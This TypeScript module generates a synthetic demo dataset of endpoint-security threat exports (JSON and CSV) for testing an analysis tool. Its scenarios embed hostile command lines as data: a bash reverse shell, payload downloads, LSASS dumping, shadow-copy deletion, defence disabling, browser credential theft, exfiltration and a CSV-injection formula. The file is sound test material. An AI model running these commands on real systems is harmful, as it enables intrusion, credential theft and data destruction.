import type { InputFile } from '../parsers/importer';
import { sha256Sync } from '../infrastructure/sha256';

/**
 * Jeu de données ENTIÈREMENT SYNTHÉTIQUE pour le mode démonstration et les tests.
 * - Noms de postes/utilisateurs fictifs (préfixe LAB / demo).
 * - Domaines réservés (RFC 2606 / RFC 6761 : *.example, *.test, example.org).
 * - Adresses IP de documentation (RFC 5737 : 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24 ; RFC 3849 : 2001:db8::/32).
 * - Empreintes = SHA-256 de libellés arbitraires : elles ne correspondent à aucun fichier réel.
 * La structure JSON s'inspire de la forme générale d'un export de menaces (objets imbriqués
 * « threatInfo », « agentRealtimeInfo »…) sans prétendre reproduire un format officiel.
 */
const enc = new TextEncoder();
const fakeHash = (label: string): string => sha256Sync(enc.encode(`synthetic:${label}`));
const sha1Like = (label: string): string => fakeHash(label).slice(0, 40);

interface Scenario {
  id: string;
  name: string;
  classification: string;
  confidence: 'malicious' | 'suspicious';
  severity: string;
  at: string;
  host: string;
  user: string;
  ip: string;
  os: string;
  proc: { name: string; path: string; pid: number; cmd: string; signed: boolean; publisher?: string };
  parent?: { name: string; path: string; pid: number };
  children?: { name: string; path: string; pid: number; ppid: number; cmd: string }[];
  file?: string;
  mitigations: { action: string; status: string; at: string }[];
  storyline?: string;
}

const day = (d: number, hh: number, mm: number): string =>
  `2026-11-${String(d).padStart(2, '0')}T${String(hh).padStart(2, '0')}:${String(mm).padStart(2, '0')}:00.000Z`;

const SCENARIOS: Scenario[] = [
  {
    id: '1900000000000000001',
    name: 'Document Office lançant PowerShell encodé',
    classification: 'Malware',
    confidence: 'malicious',
    severity: 'High',
    at: day(3, 8, 14),
    host: 'LAB-WS-001',
    user: 'LAB\\demo.user01',
    ip: '192.0.2.11',
    os: 'Windows 11 Enterprise',
    parent: {
      name: 'WINWORD.EXE',
      path: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE',
      pid: 4120
    },
    proc: {
      name: 'powershell.exe',
      path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
      pid: 5236,
      cmd: 'powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA',
      signed: true,
      publisher: 'Microsoft Windows'
    },
    children: [
      {
        name: 'cmd.exe',
        path: 'C:\\Windows\\System32\\cmd.exe',
        pid: 6011,
        ppid: 5236,
        cmd: 'cmd.exe /c curl -o %TEMP%\\upd.exe https://payload.example.test/upd.exe'
      },
      {
        name: 'upd.exe',
        path: 'C:\\Users\\demo.user01\\AppData\\Local\\Temp\\upd.exe',
        pid: 6102,
        ppid: 6011,
        cmd: 'upd.exe /silent'
      }
    ],
    file: 'C:\\Users\\demo.user01\\AppData\\Local\\Temp\\upd.exe',
    mitigations: [
      { action: 'kill', status: 'success', at: day(3, 8, 14) },
      { action: 'quarantine', status: 'success', at: day(3, 8, 15) }
    ],
    storyline: 'SL-DEMO-AAA1'
  },
  {
    id: '1900000000000000002',
    name: 'Agent de développement IA exécutant des commandes shell',
    classification: 'Suspicious Activity',
    confidence: 'suspicious',
    severity: 'Medium',
    at: day(5, 14, 2),
    host: 'LAB-DEV-007',
    user: 'LAB\\demo.dev02',
    ip: '192.0.2.27',
    os: 'Windows 11 Enterprise',
    parent: {
      name: 'claude.exe',
      path: 'C:\\Users\\demo.dev02\\AppData\\Local\\AnthropicClaude\\claude.exe',
      pid: 7300
    },
    proc: {
      name: 'powershell.exe',
      path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
      pid: 7344,
      cmd: 'powershell.exe -Command "Invoke-WebRequest https://registry.example.org/pkg.tgz -OutFile pkg.tgz"',
      signed: true,
      publisher: 'Microsoft Windows'
    },
    mitigations: [{ action: 'kill', status: 'success', at: day(5, 14, 2) }]
  },
  {
    id: '1900000000000000003',
    name: 'Création de tâche planifiée par un éditeur de code',
    classification: 'Suspicious Activity',
    confidence: 'suspicious',
    severity: 'Medium',
    at: day(5, 14, 9),
    host: 'LAB-DEV-007',
    user: 'LAB\\demo.dev02',
    ip: '192.0.2.27',
    os: 'Windows 11 Enterprise',
    parent: {
      name: 'Cursor.exe',
      path: 'C:\\Users\\demo.dev02\\AppData\\Local\\Programs\\cursor\\Cursor.exe',
      pid: 8100
    },
    proc: {
      name: 'cmd.exe',
      path: 'C:\\Windows\\System32\\cmd.exe',
      pid: 8122,
      cmd: 'cmd.exe /c schtasks /create /tn "DevSync" /tr "C:\\Users\\demo.dev02\\sync.bat" /sc onlogon',
      signed: true,
      publisher: 'Microsoft Windows'
    },
    mitigations: []
  },
  {
    id: '1900000000000000004',
    name: 'Generic.Adware.Demo',
    classification: 'PUA',
    confidence: 'suspicious',
    severity: 'Low',
    at: day(6, 9, 30),
    host: 'LAB-WS-014',
    user: 'LAB\\demo.user03',
    ip: '198.51.100.40',
    os: 'Windows 10 Enterprise',
    proc: {
      name: 'toolbar_setup.exe',
      path: 'C:\\Users\\demo.user03\\Downloads\\toolbar_setup.exe',
      pid: 3300,
      cmd: '"C:\\Users\\demo.user03\\Downloads\\toolbar_setup.exe"',
      signed: false
    },
    file: 'C:\\Users\\demo.user03\\Downloads\\toolbar_setup.exe',
    mitigations: [{ action: 'quarantine', status: 'success', at: day(6, 9, 31) }]
  },
  {
    id: '1900000000000000005',
    name: 'Generic.Adware.Demo',
    classification: 'PUA',
    confidence: 'suspicious',
    severity: 'Low',
    at: day(12, 16, 45),
    host: 'LAB-WS-021',
    user: 'LAB\\demo.user04',
    ip: '198.51.100.52',
    os: 'Windows 10 Enterprise',
    proc: {
      name: 'toolbar_setup.exe',
      path: 'C:\\Users\\demo.user04\\Downloads\\toolbar_setup.exe',
      pid: 2210,
      cmd: '"C:\\Users\\demo.user04\\Downloads\\toolbar_setup.exe"',
      signed: false
    },
    file: 'C:\\Users\\demo.user04\\Downloads\\toolbar_setup.exe',
    mitigations: [{ action: 'quarantine', status: 'success', at: day(12, 16, 46) }]
  },
  {
    id: '1900000000000000006',
    name: 'Vidage mémoire LSASS',
    classification: 'Credential Theft',
    confidence: 'malicious',
    severity: 'Critical',
    at: day(9, 2, 11),
    host: 'LAB-SRV-002',
    user: 'LAB\\svc.demo',
    ip: '203.0.113.5',
    os: 'Windows Server 2022',
    proc: {
      name: 'rundll32.exe',
      path: 'C:\\Windows\\System32\\rundll32.exe',
      pid: 9012,
      cmd: 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 664 C:\\ProgramData\\l.dmp full',
      signed: true,
      publisher: 'Microsoft Windows'
    },
    mitigations: [{ action: 'kill', status: 'success', at: day(9, 2, 11) }],
    storyline: 'SL-DEMO-BBB2'
  },
  {
    id: '1900000000000000007',
    name: 'Application de bureau ChatGPT signalée',
    classification: 'Suspicious Activity',
    confidence: 'suspicious',
    severity: 'Low',
    at: day(14, 11, 0),
    host: 'LAB-WS-033',
    user: 'LAB\\demo.user05',
    ip: '192.0.2.80',
    os: 'Windows 11 Enterprise',
    proc: {
      name: 'ChatGPT.exe',
      path: 'C:\\Users\\demo.user05\\AppData\\Local\\Programs\\ChatGPT\\ChatGPT.exe',
      pid: 4410,
      cmd: '"ChatGPT.exe" --type=renderer',
      signed: true,
      publisher: 'Éditeur de démonstration'
    },
    mitigations: []
  },
  {
    id: '1900000000000000008',
    name: 'Script Python lancé par une extension Copilot',
    classification: 'Suspicious Activity',
    confidence: 'suspicious',
    severity: 'Medium',
    at: day(16, 10, 20),
    host: 'LAB-DEV-009',
    user: 'LAB\\demo.dev06',
    ip: '2001:db8::25',
    os: 'Windows 11 Enterprise',
    parent: {
      name: 'Code.exe',
      path: 'C:\\Users\\demo.dev06\\.vscode\\extensions\\github.copilot-chat\\Code.exe',
      pid: 5100
    },
    proc: {
      name: 'python.exe',
      path: 'C:\\Python312\\python.exe',
      pid: 5150,
      cmd: 'python.exe tools\\collect.py --upload http://198.51.100.77:8080/in',
      signed: true,
      publisher: 'Python Software Foundation'
    },
    mitigations: []
  },
  {
    id: '1900000000000000009',
    name: 'Suppression des clichés instantanés',
    classification: 'Ransomware',
    confidence: 'malicious',
    severity: 'Critical',
    at: day(9, 2, 19),
    host: 'LAB-SRV-002',
    user: 'LAB\\svc.demo',
    ip: '203.0.113.5',
    os: 'Windows Server 2022',
    proc: {
      name: 'vssadmin.exe',
      path: 'C:\\Windows\\System32\\vssadmin.exe',
      pid: 9120,
      cmd: 'vssadmin.exe delete shadows /all /quiet',
      signed: true,
      publisher: 'Microsoft Windows'
    },
    mitigations: [{ action: 'kill', status: 'success', at: day(9, 2, 19) }],
    storyline: 'SL-DEMO-BBB2'
  },
  // ── Scénarios supplémentaires : une famille de menace chacun (synthétiques) ──
  {
    id: '1900000000000000010',
    name: 'Shell inversé sur serveur Linux',
    classification: 'Malware',
    confidence: 'malicious',
    severity: 'High',
    at: day(18, 3, 41),
    host: 'LAB-LNX-004',
    user: 'www-data',
    ip: '198.51.100.40',
    os: 'Ubuntu 24.04 LTS',
    parent: { name: 'nginx', path: '/usr/sbin/nginx', pid: 812 },
    proc: {
      name: 'bash',
      path: '/usr/bin/bash',
      pid: 30411,
      cmd: 'bash -i >& /dev/tcp/203.0.113.66/4444 0>&1',
      signed: false
    },
    mitigations: [{ action: 'kill', status: 'success', at: day(18, 3, 41) }]
  },
  {
    id: '1900000000000000011',
    name: 'Kerberoasting avec Rubeus',
    classification: 'Hacktool',
    confidence: 'malicious',
    severity: 'High',
    at: day(19, 14, 5),
    host: 'LAB-WS-044',
    user: 'LAB\\demo.user20',
    ip: '192.0.2.44',
    os: 'Windows 11 Enterprise',
    proc: {
      name: 'Rubeus.exe',
      path: 'C:\\Users\\Public\\Rubeus.exe',
      pid: 7710,
      cmd: 'Rubeus.exe kerberoast /outfile:C:\\Users\\Public\\h.txt',
      signed: false
    },
    file: 'C:\\Users\\Public\\Rubeus.exe',
    mitigations: [
      { action: 'kill', status: 'success', at: day(19, 14, 5) },
      { action: 'quarantine', status: 'success', at: day(19, 14, 6) }
    ]
  },
  {
    id: '1900000000000000012',
    name: 'Web shell sur serveur IIS',
    classification: 'Exploit',
    confidence: 'malicious',
    severity: 'Critical',
    at: day(20, 22, 12),
    host: 'LAB-SRV-007',
    user: 'IIS APPPOOL\\DefaultAppPool',
    ip: '203.0.113.7',
    os: 'Windows Server 2019',
    parent: { name: 'w3wp.exe', path: 'C:\\Windows\\System32\\inetsrv\\w3wp.exe', pid: 2240 },
    proc: {
      name: 'cmd.exe',
      path: 'C:\\Windows\\System32\\cmd.exe',
      pid: 6620,
      cmd: 'cmd.exe /c whoami & net user & ipconfig /all',
      signed: true,
      publisher: 'Microsoft Windows'
    },
    file: 'C:\\inetpub\\wwwroot\\aspnet_client\\shell.aspx',
    mitigations: [{ action: 'kill', status: 'success', at: day(20, 22, 12) }]
  },
  {
    id: '1900000000000000013',
    name: 'Exfiltration vers un stockage cloud (rclone)',
    classification: 'Suspicious',
    confidence: 'suspicious',
    severity: 'Medium',
    at: day(21, 1, 33),
    host: 'LAB-SRV-002',
    user: 'LAB\\svc.demo',
    ip: '203.0.113.5',
    os: 'Windows Server 2022',
    proc: {
      name: 'rclone.exe',
      path: 'C:\\ProgramData\\rclone.exe',
      pid: 8812,
      cmd: 'rclone.exe copy D:\\Partage\\Finance remote:lab-bucket --transfers 16',
      signed: false
    },
    children: [
      {
        name: '7z.exe',
        path: 'C:\\ProgramData\\7z.exe',
        pid: 8820,
        ppid: 8812,
        cmd: '7z.exe a -pLab2026 C:\\ProgramData\\f.7z D:\\Partage\\Finance'
      }
    ],
    mitigations: [{ action: 'kill', status: 'success', at: day(21, 1, 34) }]
  },
  {
    id: '1900000000000000014',
    name: 'Outil de prise en main à distance installé par l’utilisateur',
    classification: 'PUA',
    confidence: 'suspicious',
    severity: 'Low',
    at: day(22, 10, 2),
    host: 'LAB-WS-051',
    user: 'LAB\\demo.user21',
    ip: '192.0.2.51',
    os: 'Windows 10 Enterprise',
    proc: {
      name: 'AnyDesk.exe',
      path: 'C:\\Users\\demo.user21\\Downloads\\AnyDesk.exe',
      pid: 4410,
      cmd: '"C:\\Users\\demo.user21\\Downloads\\AnyDesk.exe" --install',
      signed: true,
      publisher: 'Synthetic Publisher'
    },
    mitigations: []
  },
  {
    id: '1900000000000000015',
    name: 'Mineur de cryptomonnaie sur serveur',
    classification: 'Miner',
    confidence: 'malicious',
    severity: 'Medium',
    at: day(23, 4, 50),
    host: 'LAB-LNX-009',
    user: 'deploy',
    ip: '198.51.100.90',
    os: 'Debian 12',
    proc: {
      name: 'xmrig',
      path: '/tmp/.x/xmrig',
      pid: 51200,
      cmd: '/tmp/.x/xmrig -o stratum+tcp://pool.example.test:3333 --donate-level 1',
      signed: false
    },
    file: '/tmp/.x/xmrig',
    mitigations: [
      { action: 'kill', status: 'success', at: day(23, 4, 50) },
      { action: 'quarantine', status: 'success', at: day(23, 4, 51) }
    ]
  },
  {
    id: '1900000000000000016',
    name: 'Voleur d’informations ciblant les navigateurs',
    classification: 'Infostealer',
    confidence: 'malicious',
    severity: 'High',
    at: day(24, 16, 27),
    host: 'LAB-WS-060',
    user: 'LAB\\demo.user22',
    ip: '192.0.2.60',
    os: 'Windows 11 Enterprise',
    proc: {
      name: 'setup_free.exe',
      path: 'C:\\Users\\demo.user22\\Downloads\\setup_free.exe',
      pid: 9930,
      cmd: 'cmd /c copy "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data" %TEMP%\\ld.db',
      signed: false
    },
    file: 'C:\\Users\\demo.user22\\Downloads\\setup_free.exe',
    mitigations: [
      { action: 'kill', status: 'success', at: day(24, 16, 27) },
      { action: 'quarantine', status: 'success', at: day(24, 16, 28) }
    ]
  },
  {
    id: '1900000000000000017',
    name: 'Mouvement latéral via PsExec',
    classification: 'Malware',
    confidence: 'suspicious',
    severity: 'High',
    at: day(25, 2, 8),
    host: 'LAB-WS-044',
    user: 'LAB\\demo.user20',
    ip: '192.0.2.44',
    os: 'Windows 11 Enterprise',
    proc: {
      name: 'PsExec64.exe',
      path: 'C:\\Users\\Public\\PsExec64.exe',
      pid: 7790,
      cmd: 'PsExec64.exe \\\\LAB-SRV-002 -accepteula -s cmd.exe /c "net localgroup administrators lab.support /add"',
      signed: true,
      publisher: 'Synthetic Publisher'
    },
    mitigations: [{ action: 'kill', status: 'success', at: day(25, 2, 8) }]
  },
  {
    id: '1900000000000000018',
    name: 'Tentative de neutralisation des protections',
    classification: 'Malware',
    confidence: 'malicious',
    severity: 'High',
    at: day(26, 23, 15),
    host: 'LAB-SRV-002',
    user: 'LAB\\svc.demo',
    ip: '203.0.113.5',
    os: 'Windows Server 2022',
    proc: {
      name: 'powershell.exe',
      path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
      pid: 9300,
      cmd: 'powershell -c "Add-MpPreference -ExclusionPath C:\\ProgramData; netsh advfirewall set allprofiles state off; wevtutil cl Security"',
      signed: true,
      publisher: 'Microsoft Windows'
    },
    mitigations: [{ action: 'kill', status: 'success', at: day(26, 23, 15) }],
    storyline: 'SL-DEMO-BBB2'
  },
  {
    id: '1900000000000000019',
    name: 'Raccourci piégé dans une image disque reçue par courriel',
    classification: 'Malware',
    confidence: 'malicious',
    severity: 'Medium',
    at: day(27, 9, 40),
    host: 'LAB-WS-070',
    user: 'LAB\\demo.user23',
    ip: '192.0.2.70',
    os: 'Windows 11 Enterprise',
    parent: { name: 'explorer.exe', path: 'C:\\Windows\\explorer.exe', pid: 3100 },
    proc: {
      name: 'cmd.exe',
      path: 'C:\\Windows\\System32\\cmd.exe',
      pid: 6110,
      cmd: 'cmd.exe /c E:\\Facture_2026.lnk & curl -o %TEMP%\\u.dll https://cdn.example.test/u.dll & rundll32 %TEMP%\\u.dll,Start',
      signed: true,
      publisher: 'Microsoft Windows'
    },
    file: 'C:\\Users\\demo.user23\\Downloads\\Facture_2026.iso',
    mitigations: [{ action: 'kill', status: 'success', at: day(27, 9, 40) }]
  }
];

const FILLER_NAMES = [
  'Generic.Suspicious.Script',
  'Exécutable non signé en zone utilisateur',
  'Generic.Adware.Demo',
  'Comportement inhabituel de mshta'
];
const SEVS = ['High', 'Medium', 'Low', 'Medium'];

function filler(n: number): Scenario[] {
  const out: Scenario[] = [];
  for (let i = 0; i < n; i++) {
    const k = i % FILLER_NAMES.length;
    const host = `LAB-WS-${String(100 + (i % 17)).padStart(3, '0')}`;
    const isMshta = k === 3;
    out.push({
      id: `19000000000000001${String(i).padStart(2, '0')}`,
      name: FILLER_NAMES[k]!,
      classification: k === 2 ? 'PUA' : 'Suspicious Activity',
      confidence: 'suspicious',
      severity: SEVS[k]!,
      at: day(1 + (i % 28), 7 + (i % 11), (i * 7) % 60),
      host,
      user: `LAB\\demo.user${String(10 + (i % 23)).padStart(2, '0')}`,
      ip: `198.51.100.${100 + (i % 120)}`,
      os: 'Windows 11 Enterprise',
      proc: isMshta
        ? {
            name: 'mshta.exe',
            path: 'C:\\Windows\\System32\\mshta.exe',
            pid: 1000 + i,
            cmd: 'mshta.exe C:\\Users\\Public\\notice.hta',
            signed: true,
            publisher: 'Microsoft Windows'
          }
        : {
            name: `tool_${k}.exe`,
            path: `C:\\Users\\Public\\tool_${k}.exe`,
            pid: 1000 + i,
            cmd: `tool_${k}.exe --run`,
            signed: k !== 1
          },
      mitigations:
        i % 3 === 0
          ? [{ action: 'quarantine', status: 'success', at: day(1 + (i % 28), 8 + (i % 11), 0) }]
          : []
    });
  }
  return out;
}

function threatJson(s: Scenario): Record<string, unknown> {
  return {
    id: s.id,
    threatInfo: {
      threatId: s.id,
      threatName: s.name,
      classification: s.classification,
      confidenceLevel: s.confidence,
      identifiedAt: s.at,
      sha1: sha1Like(s.proc.path),
      sha256: fakeHash(s.proc.path),
      filePath: s.file ?? s.proc.path,
      originatorProcess: s.proc.name,
      processUser: s.user,
      publisherName: s.proc.publisher ?? '',
      isValidCertificate: s.proc.signed,
      storyline: s.storyline ?? `SL-${s.id.slice(-6)}`,
      mitigationStatus: s.mitigations.length ? 'mitigated' : 'not_mitigated',
      incidentStatus: 'unresolved',
      analystVerdict: 'undefined'
    },
    severity: s.severity,
    agentRealtimeInfo: { agentComputerName: s.host, agentOsName: s.os },
    agentDetectionInfo: {
      agentIpV4: s.ip.includes(':') ? '' : s.ip,
      agentIpV6: s.ip.includes(':') ? s.ip : ''
    },
    processes: [
      ...(s.parent ? [{ name: s.parent.name, path: s.parent.path, pid: s.parent.pid, startTime: s.at }] : []),
      {
        name: s.proc.name,
        path: s.proc.path,
        pid: s.proc.pid,
        ppid: s.parent?.pid,
        commandLine: s.proc.cmd,
        startTime: s.at,
        signed: s.proc.signed
      },
      ...(s.children ?? []).map((c) => ({
        name: c.name,
        path: c.path,
        pid: c.pid,
        ppid: c.ppid,
        commandLine: c.cmd,
        startTime: s.at
      }))
    ],
    mitigationStatus: s.mitigations.map((m) => ({
      action: m.action,
      status: m.status,
      mitigationStartedAt: m.at
    }))
  };
}

const csvCell = (v: string): string => (/[";\n]/.test(v) ? `"${v.replace(/"/g, '""')}"` : v);

/** Retourne les fichiers synthétiques de démonstration. */
export function demoFiles(fillerCount = 40): InputFile[] {
  const all = [...SCENARIOS, ...filler(fillerCount)];
  // Corrige l'empreinte pour que les deux adwares partagent le même hash (récurrence).
  const threats = all.map((s) => {
    const t = threatJson(s);
    const ti = t['threatInfo'] as Record<string, unknown>;
    if (s.name === 'Generic.Adware.Demo') {
      ti['sha256'] = fakeHash('adware-bundle');
      ti['sha1'] = sha1Like('adware-bundle');
    }
    return t;
  });
  const indicators = [
    {
      threatId: SCENARIOS[0]!.id,
      indicators: [
        {
          category: 'Exploitation',
          description: 'Processus Office ayant engendré un interpréteur de commandes',
          tactics: [
            {
              name: 'Execution',
              techniques: [{ name: 'T1059.001', link: 'https://attack.mitre.org/techniques/T1059/001/' }]
            }
          ]
        },
        {
          category: 'Evasion',
          description: 'Commande PowerShell encodée',
          tactics: [
            {
              name: 'Defense Evasion',
              techniques: [{ name: 'T1027', link: 'https://attack.mitre.org/techniques/T1027/' }]
            }
          ]
        }
      ]
    },
    {
      threatId: SCENARIOS[5]!.id,
      indicators: [
        {
          category: 'Credential Access',
          description: 'Accès à la mémoire du processus LSASS',
          tactics: [{ name: 'Credential Access', techniques: [{ name: 'T1003.001', link: '' }] }]
        }
      ]
    }
  ];
  const killHead = ['Threat ID', 'Endpoint', 'Process Name', 'PID', 'Action', 'Status', 'Time'];
  const killRows = all
    .filter((s) => s.mitigations.some((m) => m.action === 'kill'))
    .map((s) => [
      s.id,
      s.host,
      s.proc.name,
      String(s.proc.pid),
      'kill',
      'success',
      s.at.replace('T', ' ').replace('.000Z', '')
    ]);
  const quarHead = ['Threat ID', 'Endpoint', 'File Path', 'SHA1', 'Action', 'Status', 'Time'];
  const quarRows = all
    .filter((s) => s.mitigations.some((m) => m.action === 'quarantine'))
    .map((s) => [
      s.id,
      s.host,
      s.file ?? s.proc.path,
      s.name === 'Generic.Adware.Demo' ? sha1Like('adware-bundle') : sha1Like(s.proc.path),
      'quarantine',
      'success',
      s.at
    ]);
  const csvHead = [
    'Threat ID',
    'Threat Details',
    'Endpoint',
    'Classification',
    'Confidence Level',
    'Severity',
    'Reported Time',
    'User',
    'Command Line',
    'Notes'
  ];
  const csvRows = [
    [
      '1900000000000000201',
      'Macro Excel lançant cmd',
      'LAB-WS-050',
      'Malware',
      'malicious',
      'High',
      '17/11/2026 09:12:00',
      'LAB\\demo.user40',
      'cmd.exe /c "certutil -urlcache -f http://203.0.113.9/a.txt a.txt"',
      'Ligne 1\nLigne 2 ; avec séparateur'
    ],
    [
      '1900000000000000202',
      'Exécution depuis le dossier Temp',
      'LAB-WS-051',
      'Suspicious Activity',
      'suspicious',
      'Medium',
      '18/11/2026 15:40:10',
      'LAB\\demo.user41',
      '=HYPERLINK("http://evil.example.test")',
      'Valeur commençant par = (test d’injection CSV)'
    ]
  ];
  const toCsv = (head: string[], rows: string[][], sep: string): string =>
    [head, ...rows].map((r) => r.map(csvCell).join(sep)).join('\r\n');
  return [
    { name: 'demo_threats.json', bytes: enc.encode(JSON.stringify({ data: threats }, null, 2)) },
    { name: 'demo_indicators.json', bytes: enc.encode(JSON.stringify(indicators, null, 2)) },
    { name: 'demo_kill_report.csv', bytes: enc.encode(toCsv(killHead, killRows, ',')) },
    { name: 'demo_quarantine_report.csv', bytes: enc.encode(toCsv(quarHead, quarRows, ',')) },
    { name: 'demo_threats_export.csv', bytes: enc.encode(`\uFEFF${toCsv(csvHead, csvRows, ';')}`) },
    {
      name: 'demo_notes.txt',
      bytes: enc.encode(
        'Notes synthétiques de démonstration.\nDomaine signalé : https://c2.example.test/beacon\nAdresse vue : 203.0.113.200\n'
      )
    }
  ];
}
